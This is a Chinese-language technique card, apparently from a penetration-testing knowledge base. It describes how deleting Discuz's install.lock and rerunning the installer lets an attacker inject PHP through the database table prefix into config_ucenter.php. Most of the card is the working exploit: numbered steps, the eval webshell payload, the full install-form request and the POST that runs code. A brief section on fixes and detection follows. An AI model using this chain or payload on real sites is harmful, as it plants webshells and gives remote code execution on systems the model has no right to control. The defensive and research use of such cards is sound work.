---
id: web-php-rce-discuz-install-lock-reinstall-tablepre-config-injection
title: Discuz 任意文件删除删 data/install.lock 后重装：数据表前缀注入 config_ucenter.php 写 webshell
type: scenario
domain: web
path: web/php/rce
technique: discuz-reinstall-tablepre-config-injection
tags:
- php
- discuz
- rce
- arbitrary-file-write
- config-injection
- install
- tablepre
- webshell
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-14'
verification:
  verified_by: V1199
  verified_at: '2026-12-14T00:54:52+08:00'
  notes: 已对照原文及全部17张图片核对；install锁定页、表前缀x);@eval写入config_ucenter.php、phpinfo回显、文件内容与安装流程分支均与卡片一致；原文未给该节版本区间，affected_versions未填正确
url: /docs/web/php/rce/web-php-rce-discuz-install-lock-reinstall-tablepre-config-injection/
draft: false
kb_aliases:
- install.lock 重装 getshell
- Discuz 重装写马
- 数据表前缀注入
- config_ucenter.php 写 shell
- save_uc_config 配置注入
- tablepre 代码注入
---

## 一句话结论

Discuz 安装程序在 `install/index.php` 仍存在的前提下，可先用任意文件删除漏洞删掉 `./data/install.lock`，再访问安装向导重新安装；安装步骤把用户提交的数据表前缀原样拼进 `config/config_ucenter.php` 的 `define('UC_DBTABLEPRE', '...')`，提交 `x');@eval($_POST[lanvnal]);('` 即在配置文件中写入可执行 PHP，访问该配置文件即 getshell。

## 原理

- **重装锁**：`install/index.php` 启动时检查 `./data/install.lock`，存在则提示「安装锁定，已经安装过了」并中止；删除该文件即可重新走安装流程。
- **install/index.php 的存留条件**：新版 Discuz 在首次登录后台时由 `source/admincp/admincp_index.php` 自动删除 `install/index.php`（`@unlink(DISCUZ_ROOT.'./install/index.php')`，若删除失败还会 dexit 提示手工删除）。因此利用窗口是「安装后尚未登录后台」或「因权限等原因未删除成功」，并非所有站点都满足。
- **表前缀写入配置**：安装数据库步骤（`db_init`）在 `DZUCFULL` 时调用 `install_uc_server()`，把 `$config`（含 `$uctablepre`）交给 `save_uc_config($config, ROOT_PATH.'./config/config_ucenter.php')`；该函数没有任何过滤，直接用 heredoc 拼 `define('UC_DBTABLEPRE', '`$ucdbname`.$uctablepre');` 后 `fwrite` 写入文件。
- **注入形态**：表前缀填 `x');@eval($_POST[lanvnal]);('`，写入结果为
  `define('UC_DBTABLEPRE', '`testdz2`.`x');@eval($_POST[lanvnal]);('ucenter_');`
  字符串在 `x');` 处闭合，随后 `@eval($_POST[...]);` 成为独立 PHP 语句，行尾多余部分被 `('ucenter_');` 抵消/忽略，文件本身仍是合法 PHP。
- **为什么成立**：配置生成器把用户输入当代码拼接（不是数据序列化），且安装程序不校验表前缀字符集；配置文件位于 Web 可访问路径，写入后直接请求即执行。
- **链条关系**：本手法本身需要「能删除 install.lock」的原语（任意文件删除漏洞，见关联卡），属于「文件删除 → 重装 → 配置注入」的组合利用。

## 触发条件

- Discuz 站点的 `install/index.php` 仍然存在（安装后未登录过后台、或自动删除失败）。
- 具备任意文件删除能力（前台或后台文件删除漏洞），能删掉 `./data/install.lock`。
- 攻击者可访问安装向导，且安装流程所需的数据库参数可用（可连库即可继续，原文环境使用本地 MySQL）。
- 配置文件目录 `config/` 可写且可被 Web 访问（默认满足）。

## 利用步骤

1. 用任意文件删除漏洞删除 `./data/install.lock`（相对站点根）。
2. 访问 `/install/index.php`，确认安装向导可进入（不再提示安装锁定）。
3. 按向导走到「安装数据库」步骤，数据库地址/库名/账号按目标可连的库填写；把「数据表前缀」改为 `x');@eval($_POST[lanvnal]);('`。
4. 提交安装，`save_uc_config` 把恶意前缀写入 `config/config_ucenter.php`。
5. 访问 `/config/config_ucenter.php`，POST `lanvnal=phpinfo();` 验证代码执行；之后可换成任意命令/文件操作代码。

## PoC

```text
# 1) 删除重装锁（借助任意文件删除漏洞，路径相对站点根）
../../../data/install.lock

# 2) 安装向导第 3 步（安装数据库）提交
step=3&install_ucenter=yes&dbinfo[dbhost]=localhost&dbinfo[dbname]=<库名>
&dbinfo[dbuser]=<用户>&dbinfo[dbpw]=<密码>
&dbinfo[tablepre]=x');@eval($_POST[lanvnal]);('
&dbinfo[adminemail]=admin@admin.com&admininfo[username]=admin
&admininfo[password]=admin&admininfo[password2]=admin&admininfo[email]=admin@admin.com

# 3) 写入后的 config/config_ucenter.php 片段
define('UC_DBTABLEPRE', '`testdz2`.`x');@eval($_POST[lanvnal]);('ucenter_');

# 4) 访问并 POST 执行
POST /config/config_ucenter.php  lanvnal=phpinfo();
```

说明：原文实测写入后访问配置文件成功执行 phpinfo()；exp 亦可脚本化（先删锁再提交安装表单）。安装目录是否可进入取决于 `install/index.php` 是否尚存，原文明确该版本首次登录后台会删除它，故成功率受限。仅限授权环境。

## 变体与关联

- [[web-generic-file-inclusion-discuz-birthprovince-profile-unlink-delete]]、[[web-generic-file-inclusion-discuz-admin-replybgnew-unlink-delete]]：提供删除 `data/install.lock` 的前台/后台原语，与本卡组成完整链。
- [[web-php-rce-var-export-stripslashes-config-injection]]、[[web-php-rce-zhicms-manage-set-siteconfig-write]]：其它「配置生成器拼接用户输入写 webshell」的同模式卡。
- [[web-php-discuz-utility-convert-saveconfig-key-injection-webshell]]：Discuz 另一处配置写入注入（utility/convert 的数组键），可与本卡对比注入点。
- 变体：若安装程序对表前缀有字符校验，可尝试换用其它写入配置的参数（如库名/用户名）或其它配置文件（config_global.php 等）；若安装目录已删，可尝试其它「删锁/删标记 → 重装/重初始化」组合。
- 边界：`install/index.php` 不存在、`data/` 不可写、或安装程序要求删除 install 目录时链断；写入的配置文件若被 Web 禁止访问也不可直接执行（仍可尝试包含）。

## 检测与防御

- **修复**：安装程序对表前缀等写配置参数做严格字符白名单；配置文件内容生成使用 var_export/常量转义而非字符串拼接。
- **加固**：安装完成后彻底删除 `install/` 目录（不要只依赖自动删除）；`config/` 移出 Web 根或禁止直接访问；`data/` 等目录不可被 Web 进程任意删除。
- **检测**：`data/install.lock` 消失后紧跟 `install/index.php` 访问；安装请求中表前缀含引号、分号、`eval` 等字符；`config/config_ucenter.php` 内容被修改或出现非常规 PHP 代码；对配置文件的异常 POST 请求。
